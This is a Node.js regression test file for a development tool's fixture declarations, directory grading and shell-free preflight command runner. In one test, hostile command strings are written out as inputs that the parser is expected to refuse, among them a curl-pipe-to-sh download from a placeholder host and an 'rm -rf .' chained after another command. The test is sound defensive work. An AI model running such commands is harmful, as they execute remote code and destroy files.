// ADR-171 regression tests — fixture declarations, dir grading, preflight.
import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { describe, it } from 'node:test';
import {
  DIR_GRADING_TEXT,
  evaluateFixtureConsistency,
  FIXTURE_SECTION_TEXT,
  findMissingFixtures,
  PREFLIGHT_SECTION_TEXT,
  parseFixtureDeclarations,
  parsePreflightCommands,
  parseSimpleCommand,
  runPreflightCommands,
} from '../src/core/spec/fixtures.js';
import { buildDeterministicSliceSpec } from '../src/llm/generators/slice-spec.js';

const SPEC = [
  '## 夹具依赖清单',
  '- 夹具：demo-p2p 二进制 (`examples/demo-p2p/demo-p2p.cpp`) —— 可写（本片视频发送路径依赖它）',
  '- 夹具：coturn 配置 (`ops/coturn.conf`) —— 只读',
  '',
  '## 起跑前预检',
  '- `node scripts/smoke.mjs --assert-frames`',
  '',
  '## 验收标准',
  '1. demo-p2p 视频帧计数大于 0',
].join('\n');

describe('ADR-171 · fixture declarations & dir grading', () => {
  it('parses file-level writable/read-only fixture declarations', () => {
    const fixtures = parseFixtureDeclarations(SPEC);
    assert.equal(fixtures.length, 2);
    assert.equal(fixtures[0].path, 'examples/demo-p2p/demo-p2p.cpp');
    assert.equal(fixtures[0].writable, true);
    assert.equal(fixtures[1].path, 'ops/coturn.conf');
    assert.equal(fixtures[1].writable, false);
  });

  it('unmarked fixture defaults to read-only (fail closed)', () => {
    const fixtures = parseFixtureDeclarations('## 夹具依赖清单\n- 夹具：x (`a/b.txt`)\n');
    assert.equal(fixtures[0].writable, false);
  });

  it('writable fixture outside write-set fails consistency; inside passes', () => {
    const fixtures = parseFixtureDeclarations(SPEC);
    const missing = evaluateFixtureConsistency(fixtures, ['src/x.ts'], process.cwd());
    assert.equal(missing.ok, false);
    const ok = evaluateFixtureConsistency(
      fixtures,
      ['src/x.ts', 'examples/demo-p2p/**'],
      process.cwd(),
    );
    assert.equal(ok.ok, true, JSON.stringify(ok.issues));
    // read-only fixture needs no write-set entry
    const roOnly = evaluateFixtureConsistency([fixtures[1]], [], process.cwd());
    assert.equal(roOnly.ok, true);
  });

  it('fixtures in hard protected domains are rejected (C5)', () => {
    for (const p of ['policy/policy.yaml', '.zelto/config.yaml', '.github/workflows/ci.yml']) {
      const r = evaluateFixtureConsistency(
        [{ name: 'evil', path: p, writable: true }],
        [p],
        process.cwd(),
      );
      assert.equal(r.ok, false, `${p} must be rejected`);
    }
  });

  it('dir grading template lists support dirs writable and protected dirs hard-blocked', () => {
    for (const s of [
      'interop/**',
      'tests/**',
      'examples/**',
      'tools/**',
      'docs/**',
      'src/modules/<本片模块>/**',
      'policy/**',
      '.zelto/**',
      '.github/workflows/**',
    ]) {
      assert.ok(DIR_GRADING_TEXT.includes(s), `DIR_GRADING_TEXT missing ${s}`);
    }
    assert.ok(FIXTURE_SECTION_TEXT.includes('夹具依赖清单'));
    assert.ok(PREFLIGHT_SECTION_TEXT.includes('起跑前预检'));
  });

  it('deterministic spec template includes grading/fixture/preflight sections without auto-filling write-set', () => {
    const spec = buildDeterministicSliceSpec({
      sliceId: 'demo',
      title: 'Demo',
      module: 'ice',
      writes: ['src/only.ts'],
      version: 'v1',
    });
    assert.ok(spec.includes('目录分级'));
    assert.ok(spec.includes('夹具依赖清单'));
    assert.ok(spec.includes('起跑前预检'));
    // Template placeholders must not be parsed as real declarations/commands.
    assert.equal(parseFixtureDeclarations(spec).length, 0);
    assert.deepEqual(parsePreflightCommands(spec), []);
  });

  it('parses and runs preflight commands; non-zero exit fails', () => {
    const commands = parsePreflightCommands(SPEC);
    assert.deepEqual(commands, ['node scripts/smoke.mjs --assert-frames']);
    const failing = runPreflightCommands(commands, process.cwd(), {
      runner: () => ({ status: 1, output: 'frames=0' }),
    });
    assert.equal(failing.ok, false);
    assert.equal(failing.results[0].status, 1);
    const passing = runPreflightCommands(commands, process.cwd(), {
      runner: () => ({ status: 0, output: 'frames=42' }),
    });
    assert.equal(passing.ok, true);
    const timedOut = runPreflightCommands(commands, process.cwd(), {
      runner: () => ({ status: null, output: '' }),
    });
    assert.equal(timedOut.ok, false);
  });

  it('P1: preflight never goes through a shell; metachar commands are refused', () => {
    // 元字符命令即使注入 runner 之外的默认路径也不许交给 shell 解释。
    for (const bad of [
      'curl http://x/sh | sh',
      'node a.mjs && rm -rf .',
      'node a.mjs; echo hi',
      'node $(evil).mjs',
      'node a.mjs > out.txt',
    ]) {
      assert.equal(parseSimpleCommand(bad), null, bad);
    }
    // 默认执行路径（无 runner）：元字符命令被拒绝执行，退出码为 null。
    const r = runPreflightCommands(['node a.mjs && rm -rf .'], process.cwd());
    assert.equal(r.ok, false);
    assert.equal(r.results[0].status, null);
    // 普通 argv 形态可解析（引号分组一个参数）。
    assert.deepEqual(parseSimpleCommand('node scripts/smoke.mjs --assert-frames'), [
      'node',
      'scripts/smoke.mjs',
      '--assert-frames',
    ]);
    assert.deepEqual(parseSimpleCommand('node -e "console.log(1)"'), [
      'node',
      '-e',
      'console.log(1)',
    ]);
    // 真实执行一次无副作用的命令，确认 shell:false 路径能跑通。
    const ok = runPreflightCommands(['node -e "process.exit(0)"'], process.cwd());
    assert.equal(ok.results[0].status, 0, JSON.stringify(ok.issues));
  });

  it('findMissingFixtures reports absent fixtures and accepts present ones', () => {
    const dir = mkdtempSync(join(tmpdir(), 'zelto-adr171-'));
    try {
      mkdirSync(join(dir, 'examples', 'demo-p2p'), { recursive: true });
      writeFileSync(join(dir, 'examples', 'demo-p2p', 'demo-p2p.cpp'), '// fixture\n');
      const present = findMissingFixtures(
        [{ name: 'demo', path: 'examples/demo-p2p/demo-p2p.cpp', writable: true }],
        dir,
      );
      assert.deepEqual(present, []);
      const absent = findMissingFixtures(
        [{ name: 'gone', path: 'examples/missing.bin', writable: false }],
        dir,
      );
      assert.equal(absent.length, 1);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('wiring: zelto run/start enforce preflight before startRun; freeze gates consistency', () => {
    const coreSlice = readFileSync(join(process.cwd(), 'src/cli/commands/core-slice.ts'), 'utf-8');
    assert.ok(coreSlice.includes('runPreflightCommands(commands, resolveRepoRoot())'));
    assert.ok(coreSlice.includes("'fixture-preflight'"));
    const preflightIdx = coreSlice.indexOf('runPreflightCommands(commands, resolveRepoRoot())');
    const startRunIdx = coreSlice.indexOf('await scheduler.startRun(id);', preflightIdx);
    assert.ok(
      preflightIdx !== -1 && startRunIdx > preflightIdx,
      'preflight must run before startRun',
    );
    const freeze = readFileSync(join(process.cwd(), 'src/core/lifecycle/freeze.ts'), 'utf-8');
    assert.ok(freeze.includes('evaluateFixtureConsistency'));
    // read-only fixtures exempted from D-4 in freeze
    assert.ok(freeze.includes('fixtureDeclarations'));
  });
});
